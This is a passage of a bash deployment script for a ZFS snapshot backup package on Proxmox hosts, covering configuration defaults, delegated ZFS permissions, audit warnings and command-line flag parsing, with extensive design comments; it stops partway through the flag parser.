#!/bin/bash
# ------------------------------------------------------------------------------
# deploy.sh -- one script, one host, everything zfs-snapshot-all needs.
#
# Replaces the old deploy_new_server.sh + deploy_backup_user.sh pair. That split
# was historical, not conceptual: it forced an ordering ("run the other one
# first") that lived in a human's head rather than in the code, duplicated the
# helpers and the repo-checkout logic, and produced two separate --check-only
# verdicts for one machine. Everything below runs in the only correct order.
#
# What it does, in order:
#   1 dependencies          6 smoke test of the shipped executables
#   2 repo checkout         7 root auto-pull cron line
#   3 shared alert state    8 delegated non-root account (optional, see below)
#   4 notify + digest
#   5 capacity alerting
#
# Idempotent: safe to re-run, every part skips what is already done. It does NOT
# touch the actual snapsend/snapget/delsnaps job lines -- those are per-host and
# belong to gen-cron.sh.
#
#   bash deploy.sh                      # host setup; maintains an existing
#                                       # delegated account if one is found
#   bash deploy.sh --check-only         # audit, change nothing
#   bash deploy.sh --alerts=immediate   # mail every finding (see below)
#   bash deploy.sh --backup-user=zfsbackup   # also CREATE the delegated account
# ------------------------------------------------------------------------------
set -uo pipefail

# ==============================================================================
#  WHAT THIS HOST GETS -- edit here, or override with a flag for one run
# ==============================================================================
# Where alerts are mailed. Defaults to local root mail, which is deliverable on
# any host without configuring anything -- a remote address baked in here would
# mean a fresh install silently mails a stranger, and the operator who needs the
# alert never learns it fired. Set it with --email=ADDR, or here for a fleet.
#
# Only used when /etc/zfs-alert.conf does not yet exist. Once that file is
# written its ZFS_ALERT_EMAIL wins at runtime and re-running deploy.sh never
# overwrites it, so changing this default cannot move an existing host's alerts.
NOTIFY_EMAIL="${NOTIFY_EMAIL:-root}"

# daily     = queue findings, ONE summary mail per host per day (default)
# immediate = mail each finding as it happens. Worth setting while bringing a
#             host up: a misconfigured job you hear about within the hour is a
#             five-minute fix, the same mistake read in tomorrow's digest has
#             already cost a night of backups.
# Only used when /etc/zfs-alert.conf does not exist yet -- an existing one is
# never overwritten, so a hand-edited mode survives every re-run.
ALERT_MODE="daily"

# The delegated non-root account. THIS VARIABLE IS ABOUT CREATION, NOT
# MAINTENANCE:
#   empty        -- never create an account, but AUTO-DETECT an existing one and
#                   keep it maintained (scripts, log rotation, alert access)
#   "zfsbackup"  -- create it if missing, then maintain it
# So a bare `bash deploy.sh` does the right thing on every host in the fleet
# without anyone having to remember which machine has an account and which does
# not; creating one stays a deliberate, explicit act.
BACKUP_USER=""
# What that account gets delegated, when it is created. These two are the stock
# Proxmox VE layout, not one site's paths: `rpool/data` is where the installer
# puts guest disks, and `rpool/ROOT/pve-1` is the root filesystem dataset the
# installer creates under that literal name regardless of the node's hostname
# (verified across three differently-named nodes). Override with --datasets="A B"
# on any host that departs from it -- a non-Proxmox host almost certainly does.
BACKUP_USER_DATASETS="rpool/data rpool/ROOT/pve-1"
BACKUP_USER_DATASETS_GIVEN=0   # set by --grant-datasets; a bare run may take the recorded list instead (see apply_recorded_grant_datasets)

# Where this host pulls its updates from -- and, for a delegated account, where
# ITS own checkout is cloned from.
#
# Deliberately NOT a hardcoded upstream URL. It is derived below from the origin
# of the checkout THIS script is running out of, so a fork deploys itself rather
# than the original author's `main`. Hardcoding it meant that anyone who cloned
# this repo got hosts that fetched somebody else's tree every hour -- their own
# commits would never reach their own machines, and an upstream change would
# land on them unreviewed.
#
# Set it here (or in the environment) only to override that derivation.
REPO_URL="${REPO_URL:-}"
# Overridable so the self-update tests can drive a throwaway checkout instead
# of the live one. Production never sets these.
# The single crontab writer, taken from BESIDE this script rather than from
# $REPO_DIR: REPO_DIR is where the repo is being deployed TO, and on a first run
# it may not exist yet, while this file is by definition next to the one being
# executed.
_DEPLOY_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# Resolve REPO_URL now that $_DEPLOY_DIR exists (see the config block above).
# `git remote get-url origin` on the checkout this file lives in is the only
# answer that is right for BOTH the upstream repo and any fork of it. The
# literal fallback is for a checkout with no origin at all (a GitHub archive, a
# copied tree): it is the RELEASE repository, never the development one
# (REV-20261028-179) -- the hourly self-update follows whatever is cloned here,
# and a tree with no Git metadata says nothing about which channel it came from.
if [ -z "$REPO_URL" ]; then
    REPO_URL="$(git -C "$_DEPLOY_DIR" remote get-url origin 2>/dev/null)"
    [ -n "$REPO_URL" ] || REPO_URL="https://github.com/AdalbertKing/zfsbackup.git"
fi

if [ -r "$_DEPLOY_DIR/lib-cron.sh" ]; then
    # shellcheck disable=SC1090
    source "$_DEPLOY_DIR/lib-cron.sh"
else
    echo "deploy.sh: cannot read $_DEPLOY_DIR/lib-cron.sh -- this checkout is incomplete; a fallback would be a fourth way of editing crontabs, which is the thing being removed" >&2
    exit 1
fi
# pc_is_dataset/account/label/port live in lib-scope.sh now. They validate the
# pairing package here and the scope file there, and the rules must be one
# thing: both are untrusted structured data arriving from another host.
# A raw recovery's key (lib-rekey.sh): shared with zfs-restore.sh's local recovery.
if [ -r "$_DEPLOY_DIR/lib-rekey.sh" ]; then
    # shellcheck disable=SC1090
    source "$_DEPLOY_DIR/lib-rekey.sh"
else
    echo "deploy.sh: cannot read $_DEPLOY_DIR/lib-rekey.sh -- this checkout is incomplete" >&2
    exit 1
fi
if [ -r "$_DEPLOY_DIR/lib-scope.sh" ]; then
    # shellcheck disable=SC1090
    source "$_DEPLOY_DIR/lib-scope.sh"
else
    echo "deploy.sh: cannot read $_DEPLOY_DIR/lib-scope.sh -- this checkout is incomplete; it carries the validators this script applies to every package it opens" >&2
    exit 1
fi
# Pairing manifests are KEY=VALUE files this script writes itself, and until
# 2026-09-03 every reader below `.`-sourced them -- executed them as bash. They
# are read as data now, through the same record_load that zfs-backup.sh uses
# for its relationship records (lib-record.sh, shared; see its header for why
# it is not lib-backup-common.sh).
if [ -r "$_DEPLOY_DIR/lib-record.sh" ]; then
    # shellcheck disable=SC1090
    source "$_DEPLOY_DIR/lib-record.sh"
else
    echo "deploy.sh: cannot read $_DEPLOY_DIR/lib-record.sh -- this checkout is incomplete; it carries the manifest reader, and sourcing a manifest instead would execute it" >&2
    exit 1
fi
# Where a peer's pairing state lives (PEER_STATE_DIR/PEER_KEY_DIR, peer_label,
# peer_manifest_path, peer_scope_path, peer_scope_granted_hash_path,
# local_keyfile_path, local_knownhosts_path): lib-pairing.sh, shared with
# zfs-backup.sh, which reads what --pair/--join write here. One layout, one
# definition -- see that file's header.
if [ -r "$_DEPLOY_DIR/lib-pairing.sh" ]; then
    # shellcheck disable=SC1090
    source "$_DEPLOY_DIR/lib-pairing.sh"
else
    echo "deploy.sh: cannot read $_DEPLOY_DIR/lib-pairing.sh -- this checkout is incomplete; it carries the pairing-state layout every --pair/--join path is built from" >&2
    exit 1
fi
# Mail delivery and the relay through a mail provider (--smtp-relay): lib-mail.sh, shared
# with zfs-backup.sh's mail window (F10 Poczta, REV-20261212-B12).
if [ -r "$_DEPLOY_DIR/lib-mail.sh" ]; then
    # shellcheck disable=SC1090
    source "$_DEPLOY_DIR/lib-mail.sh"
else
    echo "deploy.sh: cannot read $_DEPLOY_DIR/lib-mail.sh -- this checkout is incomplete; it carries the mail delivery checks and --smtp-relay" >&2
    exit 1
fi

# Every cron line deploy.sh owns lives in ONE named block. Two of them used to
# sit loose in root's crontab, indistinguishable from a human's -- see the
# header of lib-cron.sh. The name and tail match what zfs-backup.sh already
# writes, because it is the same block: host-level jobs, one owner for the
# mechanism, several requesters for the content.
CRON_HOST_BLOCK='zfs-backup-host'
CRON_HOST_TAIL='(host-level jobs kept by zfs-backup.sh -- do not hand-edit)'

REPO_DIR="${REPO_DIR:-/root/scripts/zfs-snapshot-all}"
# Shared state that outlives one run: the alert queue, and the self-update
# bookkeeping below. Defined HERE, in the config block, because the self-update
# path is dispatched near the top of the file and referenced it before its old
# mid-file definition ran -- which made every plain deploy.sh invocation die on
# `ALERT_SHARED_DIR: unbound variable`.
ALERT_SHARED_DIR="${ALERT_SHARED_DIR:-/var/lib/zfs-snapshot-all}"
# Lives here, beside the directory it sits inside, for the reason the paragraph
# above already learned the hard way: Phase 4 needs it and Phase 4 runs long
# before the pair-gate section that used to define it.
PAIR_GATE_STATE_DIR="${PAIR_GATE_STATE_DIR:-/var/lib/zfs-snapshot-all/relationships}"

# WHERE A RESTORE GRANT LIVES, and it is deliberately NOT under
# $PAIR_GATE_STATE_DIR/<label>.
#
# That directory is root:<account> mode 0775 -- group-WRITABLE by the delegated
# account, on purpose: the owner's 2026-08-06 model lets the relationship's own
# key lift a hard pause, and lifting it means unlinking a marker IN that
# directory. Anything else placed there inherits that permission.
#
# A restore grant placed there could therefore be CREATED BY THE COLLECTOR'S OWN
# ACCOUNT. The grant exists precisely to stop the collector authorising itself
# to overwrite this machine, so putting it in a directory the collector can
# write is not a weakness in the mechanism -- it is the mechanism doing nothing
# at all. `docs/design/client-granted-restore.md` § 3 said "root-owned, the
# account has read-only access" and named a path that is neither.
#
# So: a separate tree, root:root, world-readable and writable by nobody but
# root. The gate runs AS the account and only ever reads it.
RESTORE_GRANT_DIR="${RESTORE_GRANT_DIR:-/var/lib/zfs-snapshot-all/restore-grants}"

# WHAT A RESTORE NEEDS THAT A BACKUP NEVER DID, measured on the lab 2026-08-27.
#
# The relationship account on a SOURCE holds the backup set:
#     bookmark,destroy,hold,mount,release,send,snapshot
# It can read its data out and manage its own snapshots. It cannot `receive` and
# it cannot `rollback`, so a collector reaching that account today physically
# cannot overwrite the machine -- which corrects a claim made earlier in this
# work, that the capability already existed and was merely ungated. It does not
# exist.
#
# That is a better design than the one assumed, and it is the reason the grant
# issues BOTH halves together: the file that says "you may" and the delegation
# that makes it possible. Neither alone lets a restore happen, and revoking
# takes both back, so the window is exactly the grant's lifetime.
#
# `mount` and `canmount` are here because a received dataset that cannot be
# mounted is not a restored one; `create` because a subtree may need a level the
# target no longer has.
# `mountpoint` is here because a received stream carries properties and the
# receive sets them. Without it the transfer still lands but says "cannot receive
# mountpoint property: permission denied" -- a restore that put the data back and
# not the property that says where it belongs. Measured on the lab 2026-08-27.
# ONLY what a backup does not already have. The backup set on a source is
# bookmark,destroy,hold,mount,release,send,snapshot -- and `destroy` and `mount`
# are in it. Listing them here made --deny-restore revoke them too, leaving the
# account unable to prune its own snapshots or mount anything: the RESTORE was
# taken back and the BACKUP broke with it.
#
# Measured on the lab 2026-08-27, while cleaning up: after one revoke the
# account held bookmark,hold,release,send,snapshot. A grant that quietly narrows
# the capability it was supposed to leave alone is worse than one that fails to
# widen, because nothing reports it until the next prune does nothing.
RESTORE_ZFS_PERMS="${RESTORE_ZFS_PERMS:-receive,rollback,create,canmount,mountpoint}"

# alert_dir_chgrp <dir> <group> <excluded subtree>
#
# Phase 4 used to do this with a plain `chgrp -R "$ALERT_GROUP"
# "$ALERT_SHARED_DIR"`, and that swept straight through the pair-gate's
# relationship state -- which lives under the same root and is deliberately
# owned differently: root:<the relationship's own account>, so that account,
# and only it, can create or remove its disabled marker.
#
# The consequence was measured on site-a 2026-08-20 and it is not small:
# EVERY deploy.sh run re-broke the hard pause on every relationship on the host.
# `disable-client` then failed with
#     zfs-pair-gate: .../relationships/<label>/disabled.new: Permission denied
# and repairing it by hand held only until the next deploy, self-update or
# --commit-scope. A relationship-blocking mechanism that any routine run
# silently disarms is worse than one that is absent, because the operator
# believes they have it.
#
# The sweep keeps its repair job -- old alert files predating the setgid bit
# still need the group -- and simply stops walking into a subtree it does not
# own. Prune by path, and prune before -exec, so the excluded directory is
# neither changed nor descended into.
alert_dir_chgrp() {
    local dir="$1" group="$2" excluded="$3"
    find "$dir" -path "$excluded" -prune -o -exec chgrp "$group" {} +
}

# The permission set a delegated account needs to run the scripts at all. ONE
# definition, because it is delegated from two unrelated places -- Phase 8 (this
# host's own backup account) and --pair (a pull target's per-peer root). Two
# hand-kept lists is exactly how the 'delegation-verbs' contract rots.
#
# 'bookmark' is easy to leave out and fails quietly: without it every send ends
# "cannot create bookmark ... permission denied", logged as non-fatal, and the
# transfer still succeeds -- so nothing alerts. What is lost is the
# bookmark-backed incremental fallback: once the common-base SNAPSHOT is pruned
# on the source, that pair can only recover with a full resend. Found live on
# site-a pve1, 2026-07-25.
ZFS_PERMS="snapshot,destroy,send,receive,create,mount,rollback,hold,release,canmount,bookmark"
# ==============================================================================

# PROBLEMS lets --check-only return a meaningful exit code for the WHOLE host,
# account included -- so an audit can be driven from a loop over 18 hosts
# instead of being read by eye.
PROBLEMS=0
# grep_q: grep -q that reads ALL of its input (U149, 2026-11-05). Under pipefail
# `writer | grep -q` is 141 when grep leaves at the first match and the writer
# is still writing (SIGPIPE) -- a found match reported as a failure. -c reads
# to the end; its status is grep -q's (0 match, 1 none, 2 error).
grep_q() { grep -c "$@" >/dev/null; }
log() { echo ">>> $*"; }
# One problem, one count. A message opening with four spaces continues the warn
# above it (every such call in this file follows another warn), so it is printed
# but not counted: --check-only said "2 issue(s)" for one stuck mail queue
# (first install, 2026-11-04).
# warn stays one line: test/alertmail and others take it from this file with grep.
warn() { echo "!!! $*" >&2; case "$*" in "    "*) ;; *) PROBLEMS=$((PROBLEMS + 1)); ! declare -F audit_note >/dev/null || audit_note "$*" ;; esac; }
# B35 (#233, a fresh host 2026-12-18: "audit found 29 issue(s)" mixed what blocks the install
# with what the install creates): each counted warn has a kind, set by the wrappers below.
# A plain warn is "to look at"; its first line is listed again in the audit's last lines.
audit_note() {
    case "${AUDIT_KIND:-look}" in
        fix)   AUDIT_FIX=$((AUDIT_FIX + 1)) ;;
        block) AUDIT_BLOCK_LIST="${AUDIT_BLOCK_LIST}$*"$'\n' ;;
        may)   AUDIT_MAY_LIST="${AUDIT_MAY_LIST}$*"$'\n' ;;
        found) AUDIT_FOUND_LIST="${AUDIT_FOUND_LIST}$*"$'\n' ;;
        *)     AUDIT_LOOK_LIST="${AUDIT_LOOK_LIST}$*"$'\n' ;;
    esac
}
AUDIT_FIX=0; AUDIT_BLOCK_LIST=""; AUDIT_MAY_LIST=""; AUDIT_FOUND_LIST=""; AUDIT_LOOK_LIST=""
# warn_fix: what a run without --check-only creates or repairs by itself (packages, links,
# config files, cron lines, directories). warn_block: what stops the install until a person
# fixes it. warn_found: a state of this host the package did not make (decide, nothing breaks).
warn_fix()   { AUDIT_KIND=fix warn "$@"; }
warn_block() { AUDIT_KIND=block warn "$@"; }
# warn_may: a required package apt cannot fetch NOW; the install retries, the audit cannot.
warn_may()   { AUDIT_KIND=may warn "$@"; }
warn_found() { AUDIT_KIND=found warn "$@"; }
# The audit's last lines: the count split by what to do (#233). The first line is as before.
audit_summary() {
    local n
    _alist() { printf '%s' "$1" | grep . | sed 's/^ */!!!       /' >&2; }
    echo "!!! audit found $PROBLEMS issue(s) on $(hostname -s 2>/dev/null || hostname):" >&2
    n="$(printf '%s' "$AUDIT_BLOCK_LIST" | grep -c .)"
    [ "$n" -eq 0 ] || { echo "!!!   $n BLOCK the install -- a person fixes these first:" >&2; _alist "$AUDIT_BLOCK_LIST"; }
    n="$(printf '%s' "${AUDIT_MAY_LIST:-}" | grep -c .)"
    [ "$n" -eq 0 ] || { echo "!!!   $n MAY BLOCK the install -- apt cannot fetch them now; the install retries (apt-get update) and stops if that fails:" >&2; _alist "$AUDIT_MAY_LIST"; }
    [ "$AUDIT_FIX" -eq 0 ] || echo "!!!   $AUDIT_FIX the install creates or repairs by itself (${NOCHECK_HINT:-}): packages, links, config, cron lines" >&2
    n="$(printf '%s' "$AUDIT_FOUND_LIST" | grep -c .)"
    [ "$n" -eq 0 ] || { echo "!!!   $n found on this host, not made by the package -- decide:" >&2; _alist "$AUDIT_FOUND_LIST"; }
    n="$(printf '%s' "$AUDIT_LOOK_LIST" | grep -c .)"
    [ "$n" -eq 0 ] || { echo "!!!   $n to look at:" >&2; _alist "$AUDIT_LOOK_LIST"; }
    return 0
}
die() { echo "FATAL: $*" >&2; exit 1; }

CHECK_ONLY=0
SEND_TEST_MAIL=0
# --smtp-relay (first install 2026-11-18, U3): send this host's mail through the operator's
# mail provider. Empty: postfix/exim are left exactly as found, as before.
SMTP_RELAY=""
SMTP_USER=""
SMTP_FROM=""
ALERT_SITE=""   # --site: the installation (firm) named in every mail (2026-11-25)
SMTP_PASSWORD_FILE=""
SMTP_PASSWORD=""
# Seconds the test mail waits for the local queue to drain (a relay login takes longer).
MAIL_PROBE_WAIT=3
NOTIFY_EMAIL_GIVEN=0

# Set when THIS run creates the alert config, i.e. the host is being set up for
# the first time -- the only moment a delivery smoke test proves anything new.
FIRST_TIME_SETUP=0

# ---- peer pairing (--pair/--join) -- see PAIRING-DESIGN.md -----------------
PAIR_MODE=0
JOIN_MODE=0
JOIN_PACKAGE=""
JOIN_CHECK=0
# REV-20260802-033 slice 2: --join no longer grants (see do_join). Grants for a
# pull peer are a separate, deliberate act against the scope file the operator
# edited on this host -- see lib-scope.sh's header and peer_scope_path below.
COMMIT_SCOPE_MODE=0
COMMIT_SCOPE_CHECK=0
COMMIT_SCOPE_LABEL=""
# REV-20260802-033 slice 4: generates the scope file --commit-scope reads,
# from this host's own real ZFS inventory (F1/F2 -- source scope is selected
# on the SOURCE host, discovered from it, never guessed by the collector
# operator or hand-typed from memory).
DRAFT_SCOPE_MODE=0
DRAFT_SCOPE_CHECK=0
DRAFT_SCOPE_LABEL=""
# REV-20260804-039 F3: run on the PEER (this host, where --join created the
# account), tearing down that side of a pull relationship. Distinct from
# --unpair (run on the COLLECTOR, tears down ITS side and only PRINTS
# instructions for this one) -- --leave actually executes them, bounded by
# THIS host's own join manifest, never a name/UID an operator typed.
LEAVE_MODE=0
LEAVE_LABEL=""

# ---- --pause/--resume: stop (and later restore) every crontab this host
# manages, for a maintenance window (disk swap, live migration off this host)
# where new snapshots would be actively unwelcome -- not just unhelpful.
# See docs/internal/reviews/responses/ for the incident this answers: a VM migration
# off a host ahead of hardware work, where an hour of untouched cron would
# hand pvesr's own send -Rpv | recv -F cycle a set of foreign snapshots to
# contend with while it is trying to re-establish replication in the other
# direction. Goes through lib-cron.sh's own lock/read-back, same as every
# other writer -- this is one more requester, not a bypass.
# GIVEN is tracked apart from the value, and it is not a nicety. The dispatch
# used to be `[ -n "$ALLOW_RESTORE_LABEL" ]`, so `--allow-restore=` with an
# empty value fell straight through it and deploy.sh went on to Phase 1 and
# started installing packages on the host. A verb that answers a PERMISSION
# question must never provision the machine on its way past -- that is the
# reviewer's F4 finding of 2026-08-26, and a typo is exactly how it recurs.
# Same discriminator deploy.sh already uses for --bandwidth.
ALLOW_RESTORE_GIVEN=0
DENY_RESTORE_GIVEN=0
SHOW_RESTORE_GIVEN=0
ALLOW_RESTORE_LABEL=""
DENY_RESTORE_LABEL=""
SHOW_RESTORE_LABEL=""
# `replace` is never implied. Owner direction 2026-08-26 ("REPLACE jawnie przy
# nadawaniu"): a grant that lets the collector write into free space must not
# also let it destroy what is already there. The operator says so when they are
# calm, not when the machine is already broken.
ALLOW_RESTORE_REPLACE=0
PAUSE_MODE=0
RESUME_MODE=0
# Default --pause/--resume touch only OUR managed blocks (comment out the
# body, leave everything else in the crontab running). --fullcron opts into
# the old, blunter behaviour: replace the WHOLE crontab with one placeholder
# line. See do_pause_blocks_one/do_pause_one below for why both still exist.
FULLCRON_MODE=0
# Whether this host lets the joining peer freeze its guests (remote quiesce).
# Deliberately a LOCAL flag, not a field in the package: freezing a guest is
# real power -- whoever can freeze can cause an outage by never thawing, and the
# script that performs the thaw is streamed BY THE COLLECTOR. So the decision
# belongs to the owner of the source host, not to the party asking for access.
# Off by default; without it remote quiesce simply refuses, loudly.
ALLOW_QUIESCE=0
# REV-20260802-028. --allow-quiesce REPLACES the whitelist, and that is right
# for enrolment: re-running --join with a narrower dataset list is supposed to
# drop what was removed, and the suite pins it. It is wrong for a REMEDIATION,
# where the caller knows only the datasets one config needs and the file may
# also carry grants from another config, an older deployment or a manual job.
# --add-quiesce is the merge-only, idempotent variant: same provisioning, union
# instead of overwrite.
QUIESCE_MERGE=0
# Account whose quiesce grant --revoke-quiesce should remove (join-side teardown).
REVOKE_QUIESCE_ACCOUNT=""
SELF_UPDATE=0
ROLLBACK=0
RESUME_UPDATES=0
HOLD_UPDATES=0
ENABLE_BEEP=0   # REV-20261214-B16
DISABLE_BEEP=0
BEEP_STATUS=0    # #R1: read-only readiness of the beep, for add-replica
# Where an unpacked package lives while it is being checked. Global so the
# EXIT trap can still see it; see do_join.
JOIN_WORKDIR=""
# While a guided --join is in progress, every non-zero exit ends with one
# stable command that resumes the whole operation. Low-level diagnostics may
# explain the cause, but the operator never has to reconstruct which internal
# subcommand comes next.
JOIN_RERUN_NEEDED=0
JOIN_RERUN_COMMAND=""
deploy_exit_cleanup() {
    local rc=$?
    rm -rf "${JOIN_WORKDIR:-}"
    if [ "$rc" -ne 0 ] && [ "${JOIN_RERUN_NEEDED:-0}" -eq 1 ]; then
        printf '\nRE-RUN EXACTLY: %s\n' "$JOIN_RERUN_COMMAND" >&2
    fi
    return "$rc"
}
PEER_ROLE="pull"
PEER_HOST=""
PEER_DATASETS=""
# LAB6 pass 7 F-1 (2026-08-22): what the COLLECTOR NAMED, for a mode-based
# relationship whose dataset LIST is still the source's to decide. Not a
# second dataset list and never granted from -- it exists so the source's
# --draft-scope can default its ACTIVE section to the request instead of to
# the whole estate. Empty for a bare `add-client --mode=...`, which genuinely
# named nothing; non-empty only for the one-command form
# `--source=HOST:DATASET --mode=sync`, which named a dataset and then dropped
# it on the floor. Measured live: an enrolment naming hdd/lab6chain drafted a
# scope covering hdd/vm-disks and rpool/data -- 5.4T of production -- with the
# printed next step being "run --commit-scope on the source".
PEER_REQUESTED=""
PEER_TARGET=""
PEER_LANDING=""
# Empty means "no cap on this link", which is also what every pairing made
# before this field existed says by saying nothing.
PEER_BANDWIDTH=""
# Same discriminator as PEER_PORT_GIVEN below, and it exists for the same reason
# the --local-user=root incident taught this tree: an EMPTY value given on
# purpose and a value never given are different facts, and "$PEER_BANDWIDTH is
# empty" cannot tell them apart. Without this, inheriting the manifest's cap on
# a bare re-pair would also make `--bandwidth=` (the way to REMOVE a cap)
# impossible -- the fix for one silent loss would have created another.
PEER_BANDWIDTH_GIVEN=0
# REV-20260802-033 slice 5 (F1): the alternative to --peer-datasets for a
# pull relationship -- the collector operator names a MODE instead of a
# source dataset list they cannot be expected to know yet. Empty means
# "not given" (the existing expert --peer-datasets path).
PEER_MODE=""
PEER_AS="delegated"
PEER_PORT="22"
# "22" is also what an omitted --port looks like, so a re-pair or --rotate had
# no way to tell "the admin wants 22" from "the admin didn't say" and quietly
# reset a non-standard port back to the default -- the same drift the manifest
# already guards against for role/target/--as.
PEER_PORT_GIVEN=0
PEER_ROTATE=0
PEER_REVOKE_OLD=0
PEER_DRAFT_CONFIG=0
PEER_UNPAIR=0
# REV-20260802-033 slice 9 / U10: opt-in, off by default -- see do_pair's own
# comment above the block this gates for the three conditions that make it
# safe (finalize stays local always; rides the pin already established by
# ssh-keyscan above; the peer's manifest records the remote origin).
PEER_JOIN_REMOTELY=0
# Ceiling on each remote step of --join-remotely (the scp and the ssh). Not a
# performance figure: the transfer is a small tarball and the remote --join is
# short, so anything this large means something is stuck rather than slow. It
# exists so a stall cannot outlive the operator's patience, and it is generous
# on purpose -- a bound that fires during normal work would be worse than none,
# because the first thing anyone does with a flaky timeout is remove it.
PEER_REMOTE_JOIN_TIMEOUT="${PEER_REMOTE_JOIN_TIMEOUT:-300}"
# The LOCAL account that will actually run the generated jobs. Independent of
# --as, which names the account on the PEER: one is who we log in as there, the
# other is who runs cron here. Empty means root runs the jobs.
PEER_LOCAL_USER=""
# Opt-in for a --peer name that resolves outside RFC1918. Off by default, see
# assert_peer_address_sane.
PEER_ALLOW_PUBLIC=0
UNINSTALL_MODE=0
UNINSTALL_YES=0

while [ "$#" -gt 0 ]; do
    case "$1" in
        --check-only|--plan) CHECK_ONLY=1; shift ;;
        # --plan is the package-wide audit verb (zfs-backup.sh --plan,
        # zfs-restore.sh --plan); --check-only stays as the historical name.
        # Basket C: deploy.sh and zfs-backup.sh were the only two tools without
        # --version; the checkout SHA is the honest version here, because
        # deployment IS the hourly git pull.
        --version) echo "deploy.sh (zfs-snapshot-all) $(git -C "$_DEPLOY_DIR" rev-parse --short HEAD 2>/dev/null || echo unknown)$([ -r "$_DEPLOY_DIR/RELEASE-OF" ] && printf ' -- release of %s' "$(head -c 12 "$_DEPLOY_DIR/RELEASE-OF")")"; exit 0 ;;
        --test-mail)    SEND_TEST_MAIL=1; shift ;;
        --alerts=*)     ALERT_MODE="${1#*=}"; shift ;;
        --alerts)       ALERT_MODE="${2:-}"; shift 2 ;;
        --backup-user=*) BACKUP_USER="${1#*=}"; shift ;;
        --backup-user)  BACKUP_USER="${2:-}"; shift 2 ;;
        # --grant-datasets is the honest name: this is the `zfs allow`
        # WHITELIST for the delegated account, not a replication list --
        # zfs-backup.sh add-client has a --datasets that means "what to
        # replicate", and one word carrying both meanings across the two
        # commands is how a whitelist ends up shaped like a request (basket A2).
        # --datasets stays accepted; every existing script keeps working.
        # Normalised AT THE DOOR like --peer-datasets: the package list grammar
        # is the comma (dataset_list_split), the space form was storage leaking
        # outward. Both parse; internally the space form flows on unchanged.
        --grant-datasets=*|--datasets=*) BACKUP_USER_DATASETS="$(dataset_list_split "${1#*=}" | tr '\n' ' ')"; BACKUP_USER_DATASETS="${BACKUP_USER_DATASETS% }"; BACKUP_USER_DATASETS_GIVEN=1; shift ;;
        --grant-datasets|--datasets)     BACKUP_USER_DATASETS="$(dataset_list_split "${2:-}" | tr '\n' ' ')"; BACKUP_USER_DATASETS="${BACKUP_USER_DATASETS% }"; BACKUP_USER_DATASETS_GIVEN=1; shift 2 ;;
        --email=*)      NOTIFY_EMAIL="${1#*=}"; NOTIFY_EMAIL_GIVEN=1; shift ;;
        --email)        NOTIFY_EMAIL="${2:-}"; NOTIFY_EMAIL_GIVEN=1; shift 2 ;;
        --smtp-relay=*) SMTP_RELAY="${1#*=}"; shift ;;
        --smtp-relay)   SMTP_RELAY="${2:-}"; shift 2 ;;
        --smtp-user=*)  SMTP_USER="${1#*=}"; shift ;;
        --smtp-user)    SMTP_USER="${2:-}"; shift 2 ;;
        --smtp-from=*)  SMTP_FROM="${1#*=}"; shift ;;
        --site=*)       ALERT_SITE="${1#*=}"; shift ;;
        --site)         ALERT_SITE="${2:-}"; shift 2 ;;
        --smtp-from)    SMTP_FROM="${2:-}"; shift 2 ;;
        # No --smtp-password=: a password on the command line is visible to every
        # user in `ps` and stays in the shell history.
        --smtp-password-file=*) SMTP_PASSWORD_FILE="${1#*=}"; shift ;;
        --smtp-password-file)   SMTP_PASSWORD_FILE="${2:-}"; shift 2 ;;
        --pair)         PAIR_MODE=1; shift ;;
        --join=*)       JOIN_MODE=1; JOIN_PACKAGE="${1#*=}"; shift ;;
        --join)         JOIN_MODE=1; JOIN_PACKAGE="${2:-}"; shift 2 ;;
        --self-update)     SELF_UPDATE=1; shift ;;
        --rollback)        ROLLBACK=1; shift ;;
        --resume-updates)  RESUME_UPDATES=1; shift ;;
        --hold-updates)    HOLD_UPDATES=1; shift ;;
        --enable-beep)     ENABLE_BEEP=1; shift ;;   # REV-20261214-B16
        --disable-beep)    DISABLE_BEEP=1; shift ;;  # REV-20261214-B16
        --beep-status)     BEEP_STATUS=1; shift ;;   # #R1
        --allow-quiesce) ALLOW_QUIESCE=1; shift ;;
        --add-quiesce)   ALLOW_QUIESCE=1; QUIESCE_MERGE=1; shift ;;
        --revoke-quiesce=*) REVOKE_QUIESCE_ACCOUNT="${1#*=}"; shift ;;
        --revoke-quiesce)   REVOKE_QUIESCE_ACCOUNT="${2:-}"; shift 2 ;;
        --join-check=*) JOIN_CHECK=1; JOIN_PACKAGE="${1#*=}"; shift ;;
        --join-check)   JOIN_CHECK=1; JOIN_PACKAGE="${2:-}"; shift 2 ;;
        --commit-scope=*)       COMMIT_SCOPE_MODE=1; COMMIT_SCOPE_LABEL="${1#*=}"; shift ;;
        --commit-scope)         COMMIT_SCOPE_MODE=1; COMMIT_SCOPE_LABEL="${2:-}"; shift 2 ;;
        --draft-scope=*)        DRAFT_SCOPE_MODE=1; DRAFT_SCOPE_LABEL="${1#*=}"; shift ;;
        --draft-scope)          DRAFT_SCOPE_MODE=1; DRAFT_SCOPE_LABEL="${2:-}"; shift 2 ;;
        --leave=*)               LEAVE_MODE=1; LEAVE_LABEL="${1#*=}"; shift ;;
        --leave)                 LEAVE_MODE=1; LEAVE_LABEL="${2:-}"; shift 2 ;;
        --uninstall)             UNINSTALL_MODE=1; shift ;;
        --yes)                   UNINSTALL_YES=1; shift ;;
        --draft-scope-check=*)  DRAFT_SCOPE_CHECK=1; DRAFT_SCOPE_LABEL="${1#*=}"; shift ;;
        --draft-scope-check)    DRAFT_SCOPE_CHECK=1; DRAFT_SCOPE_LABEL="${2:-}"; shift 2 ;;
        --commit-scope-check=*) COMMIT_SCOPE_CHECK=1; COMMIT_SCOPE_LABEL="${1#*=}"; shift ;;
        --commit-scope-check)   COMMIT_SCOPE_CHECK=1; COMMIT_SCOPE_LABEL="${2:-}"; shift 2 ;;
        --pause)        PAUSE_MODE=1; shift ;;
        --allow-restore=*) ALLOW_RESTORE_LABEL="${1#*=}"; ALLOW_RESTORE_GIVEN=1; shift ;;
        --deny-restore=*)  DENY_RESTORE_LABEL="${1#*=}"; DENY_RESTORE_GIVEN=1; shift ;;
        --show-restore=*)  SHOW_RESTORE_LABEL="${1#*=}"; SHOW_RESTORE_GIVEN=1; shift ;;
        --replace)         ALLOW_RESTORE_REPLACE=1; shift ;;
        --resume)       RESUME_MODE=1; shift ;;
        --fullcron)     FULLCRON_MODE=1; shift ;;
        --role=*)       PEER_ROLE="${1#*=}"; shift ;;
        --role)         PEER_ROLE="${2:-}"; shift 2 ;;
        # --host= is the alias: zfs-backup.sh's normal form for the other
